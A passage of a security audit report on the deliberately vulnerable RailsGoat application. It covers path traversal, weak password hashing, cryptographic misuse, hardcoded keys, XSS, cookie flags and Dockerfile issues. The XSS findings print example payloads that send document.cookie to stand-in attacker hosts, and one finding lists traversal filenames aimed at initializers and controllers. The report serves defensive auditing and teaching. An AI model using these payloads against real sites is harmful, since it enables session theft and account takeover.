- **Explanation**: `file.original_filename` is taken verbatim from the client-supplied `Content-Disposition` header and is not sanitized with `File.basename` or a whitelist. A filename like `../../config/initializers/evil.rb` or `../../../app/controllers/backdoor_controller.rb` escapes the `public/data` directory, letting an attacker overwrite any file the process can write — including Rails initializers, routes, or models — leading to code execution. The write is also non-atomic and truncates the target file (`wb+`), enabling destructive overwrite of existing files.

### [MEDIUM] Unrestricted File Upload Without Content/Type Validation
- **File**: `app/models/benefits.rb:4-11`
- **CWE**: CWE-434
- **Evidence**:
```ruby
def self.save(file, backup = false)
  data_path = Rails.root.join("public", "data")
  ...
  f.write file.read
```
- **Explanation**: The upload is stored under `public/`, a directory served directly by the web server, with no extension whitelist, MIME check, or size limit. An attacker can upload `.html`/`.svg` files containing JavaScript, which are then served from the application's own origin, resulting in stored XSS with access to the session cookies of any user visiting the link. Combined with the traversal above, this also permits planting executable content in the served directory.

## app/models/user.rb

### [HIGH] Unsalted MD5 used for password hashing
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-328
- **Evidence**:
```ruby
if user.password == Digest::MD5.hexdigest(password)
```
```ruby
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as a raw, unsalted MD5 digest. MD5 is extremely fast to compute (~10^10 hashes/sec on commodity GPUs), so any database leak (SQLi, backup dump, insider) allows offline brute force/cracking of all user passwords at effectively negligible cost. A rainbow table also works because there is no per-user salt, so identical passwords produce identical hashes across the whole user base. The fix is to use a slow, salted KDF such as `bcrypt`, `scrypt`, `argon2id` (e.g. `has_secure_password` or `Devise`).

### [MEDIUM] Predictable / deterministic authentication token derived from the user id
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(column)
  loop do
    self[column] = Encryption.encrypt_sensitive_value(self.id)
    break unless User.exists?(column => self[column])
  end
```
- **Explanation**: The `auth_token` (the value used to identify/authenticate a user) is not a random value; it is the encryption of the sequential integer primary key `self.id`. If `Encryption.encrypt_sensitive_value` is deterministic (the typical case for an "encrypt sensitive value" helper — deterministic encryption is what makes the value searchable/decryptable), then the token for user id `N` is always the same ciphertext, and an attacker can simply encrypt candidate ids `1, 2, 3, ...` and compare against tokens obtained from the users table, or replay them against any endpoint that accepts `auth_token`. The `User.exists?` uniqueness loop adds no entropy. Session/auth tokens must be generated with a CSPRNG (`SecureRandom.hex(32)`) and stored hashed.

### [MEDIUM] Password strength validation only applied on create
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-521
- **Evidence**:
```ruby
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
                     on: :create,
                     if: :password
```
- **Explanation**: Because of `on: :create`, any later update that changes `password` (e.g. a "change my password" or admin reset flow) skips the presence/length/confirmation validation entirely, allowing empty, 1-character, or mismatched-confirmation passwords to be persisted. The `if: :password` guard further means the validation is skipped whenever the attribute is blank. Password policy should be enforced on every write (drop `on: :create`).

### [MEDIUM] User enumeration and non-constant-time password comparison
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
if user.password == Digest::MD5.hexdigest(password)
  auth = user
else
  raise "Incorrect Password!"
end
```
- **Explanation**: The error messages distinguish "email doesn't exist" from "Incorrect Password", letting an attacker enumerate valid registered accounts and then focus password attacks on them; the raised message also echoes attacker-controlled input into logs (log injection / potential XSS if errors are rendered). In addition, the digest comparison uses `==`, which short-circuits on the first differing byte, leaking timing information about how much of the hash matched. Use a generic error message and `ActiveSupport::SecurityUtils.secure_compare` (or `Rack::Utils.secure_compare`).

### [LOW] `authenticate` class method is unintentionally public
- **File**: `app/models/user.rb:41`
- **CWE**: CWE-693
- **Evidence**:
```ruby
private

def self.authenticate(email, password)
```
- **Explanation**: `private` only affects instance methods; `def self.authenticate` defines a singleton method that remains publicly callable on `User`. This exposes the authentication primitive (with its enumeration-prone exceptions) to any code path and is a defense-in-depth failure — the method should be explicitly declared `private_class_method :authenticate` or moved into a dedicated authentication service.

## app/models/work_info.rb

### [HIGH] Sensitive SSN persisted in cleartext — encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
```
- **Explanation**: `encrypt_ssn` is the only routine that converts the plaintext `SSN` attribute into the `encrypted_ssn` column (and it nils out `self.SSN`). Because the `before_save` hook is commented out, the callback never runs, so every `WorkInfo` row is written to the database with the raw, unmasked Social Security Number in the `ssn` column. Any read access to the table (SQL injection elsewhere, a read-only replica, a DB dump, a backup, a log of SQL statements, or an over-broad `select *` in an admin panel / reporting job) discloses every user's SSN in the clear. The presence of `encrypt_ssn`/`decrypt_ssn` gives a false impression that the data is protected at rest.

### [HIGH] Static IV reused for every encryption of a user's SSN (AES-CBC IV reuse)
- **File**: `app/models/work_info.rb:12`
- **CWE**: CWE-329
- **Evidence**:
```ruby
  def encrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.encrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
    self.SSN = nil
  end
```
```ruby
  def iv
    raise "No IV for this User" unless self.key_management.try(:iv).present?
    self.key_management.iv
  end
```
- **Explanation**: The IV is not generated per encryption operation; it is a fixed value stored once per user in `key_management.iv` and reused for every subsequent encryption of that user's SSN (e.g., on each profile update / re-save). Reusing the same key **and** the same IV in CBC mode means `C1 ⊕ C2 = P1 ⊕ P2`, so an attacker who obtains two ciphertexts of the same user's SSN (old and new values, or two records sharing the key/IV) can recover the XOR of the plaintexts, and since SSNs are low-entropy, partially known values (first digits, last four) are recoverable by brute force over the remaining space. It also leaks whether two records have identical plaintext. The `if iv != nil` guard is dead code — the `iv` method raises when no IV exists — so the IV is always the reused per-user value.

### [MEDIUM] Unauthenticated AES-CBC encryption of SSN (no HMAC/AEAD)
- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-353
- **Evidence**:
```ruby
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: The ciphertext is raw AES-CBC output with no integrity tag (no HMAC, no AES-GCM). The decryption routine therefore accepts attacker-modified ciphertext, and the `aes.final` call will emit a distinguishable padding error on invalid padding. This enables a classic CBC padding-oracle attack: if any code path surfaces a difference between a padding error and a successful decryption (e.g. a 500 vs. 200 response, or a rescued exception message), an attacker with write access to the `encrypted_ssn` column can decrypt the SSN byte-by-byte without knowing the key. Use an AEAD mode (`aes-256-gcm`) with a random per-record IV and an authentication tag.

### [MEDIUM] Single global static encryption key for all users' SSNs, truncated to 32 characters
- **File**: `app/models/work_info.rb:29`
- **CWE**: CWE-321
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
```ruby
    aes.key = key[0..31]
```
- **Explanation**: All users' SSNs are encrypted under one application-wide constant `KEY` rather than a per-user key (the per-user `key_management` record only holds the IV). A single leak of that constant (committed config, ENV default, container image, backup, or a `KEY = '...'` literal in an initializer) compromises every SSN in the system, and there is no per-user revocation. In addition, `key[0..31]` silently truncates the key material: if `KEY` is a 64-character hex string, only the first 32 hex characters (128 bits) are used, halving the effective key strength of the advertised `aes-256-cbc`; if `KEY` is shorter than 32 characters, `OpenSSL::Cipher#key=` raises, so encryption fails closed only by accident. The key should be sourced from a secrets manager/KMS, be per-user (derived via HKDF from the user's key material), and be used at full length with an AEAD cipher.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is a user-supplied profile attribute (set at signup or via account settings). Calling `.html_safe` marks the value as trusted HTML, so Rails' automatic output escaping is disabled and the raw value is injected into the page. An attacker who registers an account with a first name such as `<script>fetch('https://evil.example/steal?c='+document.cookie)</script>` (or `<img src=x onerror=...>`) stores that payload in the database. Every page that renders the authenticated header — including pages viewed by other users and by administrators — executes the injected script in the victim's browser. This enables session/cookie theft, CSRF-token exfiltration, account takeover of privileged accounts (e.g., admin), and defacement. The comment in the code indicates the escaping was deliberately bypassed "because it says safe," which is a misunderstanding of `html_safe`'s semantics. The fix is to remove `.html_safe` and render the value normally (or sanitize it with a strict allowlist such as `sanitize(current_user.first_name, tags: [], attributes: [])`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written into DOM with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
```
- **Explanation**: The script reads the URL fragment (`location.hash`), takes the value after the first `=`, URL-decodes it, and concatenates it directly into an HTML string passed to `document.write()`. Because the value is inserted as raw HTML, an attacker can craft a fragment such as `#x=<img src=x onerror=alert(document.cookie)>` (or `#x=<script>fetch('https://evil.tld/?c='+document.cookie)</script>`) and deliver the link to a victim. No server-side rendering or escaping is involved, so the payload executes in the victim's browser in the context of the application's origin, on the unauthenticated login page. Impact: session/cookie theft, credential phishing (e.g., injecting a fake login form or overlaying content), and account takeover. The `try/catch` only suppresses parse errors and provides no sanitization; the fix is to assign the value via `textContent` (or escape it) instead of building HTML strings.

## config/initializers/constants.rb

### [MEDIUM] Hardcoded cryptographic salt committed to source control
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive access-token hashes is stored as a literal in a tracked initializer file. Anyone with read access to the repository (developers, CI logs, forks, leaked `.git` history, or a compromised artifact) learns the salt, and since the value is identical for every deployment/environment it is effectively a global constant rather than a per-record random salt. A predictable, shared salt removes the per-user salt benefit: precomputed rainbow tables and cross-account correlation become possible, and if the salt is the only secret protecting the token derivation, the whole token scheme degrades to a plain unsalted hash. The salt should be generated randomly per secret/token and persisted in a secret store (Rails credentials / ENV), not hardcoded.

### [MEDIUM] Hardcoded, static initialization vector (IV) for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed initialization vector is embedded in source and reused for every encryption operation. With CBC-style modes a static IV means identical plaintext blocks produce identical ciphertext blocks, leaking equality of plaintexts (e.g. repeated values across records) and enabling chosen-plaintext/cut-and-paste style manipulation of ciphertext; it also destroys semantic security (IND-CPA). Because the IV lives in the repository it is public to anyone with code access, so it provides no cryptographic protection at all. The IV must be random and unique per encryption, generated at runtime and stored alongside the ciphertext.

### [MEDIUM] Cryptographic material hardcoded in version-controlled source
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-321
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: Both values are cryptographic material (salt and IV) shipped in the application source and baked into the deployed artifact/image. They are therefore disclosed to every developer, to anyone who can pull the image or read the repo, and they persist in Git history even if later "fixed". Secrets and IVs must be supplied at runtime via environment variables, Rails encrypted credentials, or a managed secret store, and rotated if the repository has ever been exposed.

## config/initializers/key.rb

### [LOW] Hardcoded secret key committed in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```ruby
    KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The secret key used by the application (typically for `ActiveSupport::MessageVerifier`, `secret_key_base`, cookie/session signing, or other cryptographic operations) is hardcoded as a literal string in a file tracked in version control. Any developer, CI job, or attacker with read access to the repository (or to a leaked artifact/backup containing it) knows the key, so any data protected with it (signed/encrypted cookies, signed IDs, password reset tokens, etc.) can be forged or decrypted. The key is also trivially guessable in structure, so even if this branch were never used, a deployment that accidentally runs with `Rails.env != "production"` (e.g. staging, a misconfigured `RAILS_ENV`, or a container image built without the production env set) would silently use this weak, publicly known key. Additionally, the `if Rails.env.production?` branch never assigns `KEY`, so production behavior depends on an undefined constant rather than a securely injected secret (e.g. `ENV["SECRET_KEY_BASE"]` or Rails encrypted credentials), which encourages operators to "fix" the crash by copying the hardcoded value into production.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie missing HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, so it is readable from JavaScript via `document.cookie`. Any cross-site scripting (or other script-injection) flaw elsewhere in the application lets an attacker exfiltrate the victim's session cookie and replay it to hijack the authenticated session. Rails' default is `httponly: true`; disabling it removes a key defense-in-depth layer against session theft. The value should be left at the default (`httponly: true`).

### [MEDIUM] Session cookie missing Secure flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Explanation**: The `cookie_store` configuration sets only `key` and `httponly`; no `secure: true` option is given, so the session cookie will be transmitted over plain HTTP as well as HTTPS. A network attacker (e.g. on shared Wi-Fi, or via SSL-stripping) can sniff the `_railsgoat_session` value and hijack the victim's authenticated session. The store should be configured with `secure: true` (and `same_site: :lax`) so the cookie is only sent over TLS and is not attached to cross-site requests.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated, end-of-life base image with unpatched Ruby/OpenSSL vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6 reached end-of-life on 2022-04-12 and the `ruby:2.6.5` tag is frozen at a 2020 build. It ships an old OpenSSL (1.1.1d-era), old Ruby stdlib, and old Debian packages, none of which receive security patches. Any CVE disclosed against Ruby 2.6.x, its bundled OpenSSL, or the Debian base remains permanently exploitable in this image. The tag is also not pinned by digest, so the image content is not reproducible and can be silently replaced upstream. The image should be rebuilt on a supported Ruby release (3.x) with a pinned digest.

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: No `USER` instruction is present, so the entrypoint process runs as UID 0. If the application is compromised (e.g. via a deserialization bug, template injection, or a vulnerable gem), the attacker inherits root inside the container, which permits writing to any path, tampering with the installed gems/bundle, and pivoting to other resources reachable from the pod's service account token. The `chgrp 0`/`g+rwX` pattern is the OpenShift arbitrary-UID convention, but it still requires an explicit non-root `USER` (e.g. `USER 1001`) to avoid root execution.

### [MEDIUM] `ADD . /myapp` copies the entire build context, risking leakage of secrets and VCS metadata
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the whole Docker build context into the image layer, including `.git/`, `.env`, local config files, editor backups, and any credentials accidentally present in the working tree. These files remain readable in the image (and in any pushed registry image) even if later layers appear to remove them, because layer contents are recoverable. In addition, `ADD` on a local path applies implicit extraction semantics that differ from `COPY` and can produce unexpected results. Use `COPY` with an explicit allow-list of files and add a `.dockerignore` excluding `.git`, `.env*`, and credential material.

### [LOW] Package installation without version pinning, cleanup, or minimal component set
- **File**: `openshift-configs/Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: Packages are installed from the (now archived) Debian Buster repositories with no version pinning, so the build is non-reproducible and can pull in unfixed versions. `build-essential` (gcc, make, libc6-dev) and `nodejs` are installed into the runtime image, expanding the attack surface of a container that only needs to run the app. The apt lists are also left in the image. Build tooling should live in a multi-stage builder stage and the runtime stage should install only `libpq5` with `--no-install-recommends`, followed by `rm -rf /var/lib/apt/lists/*`.
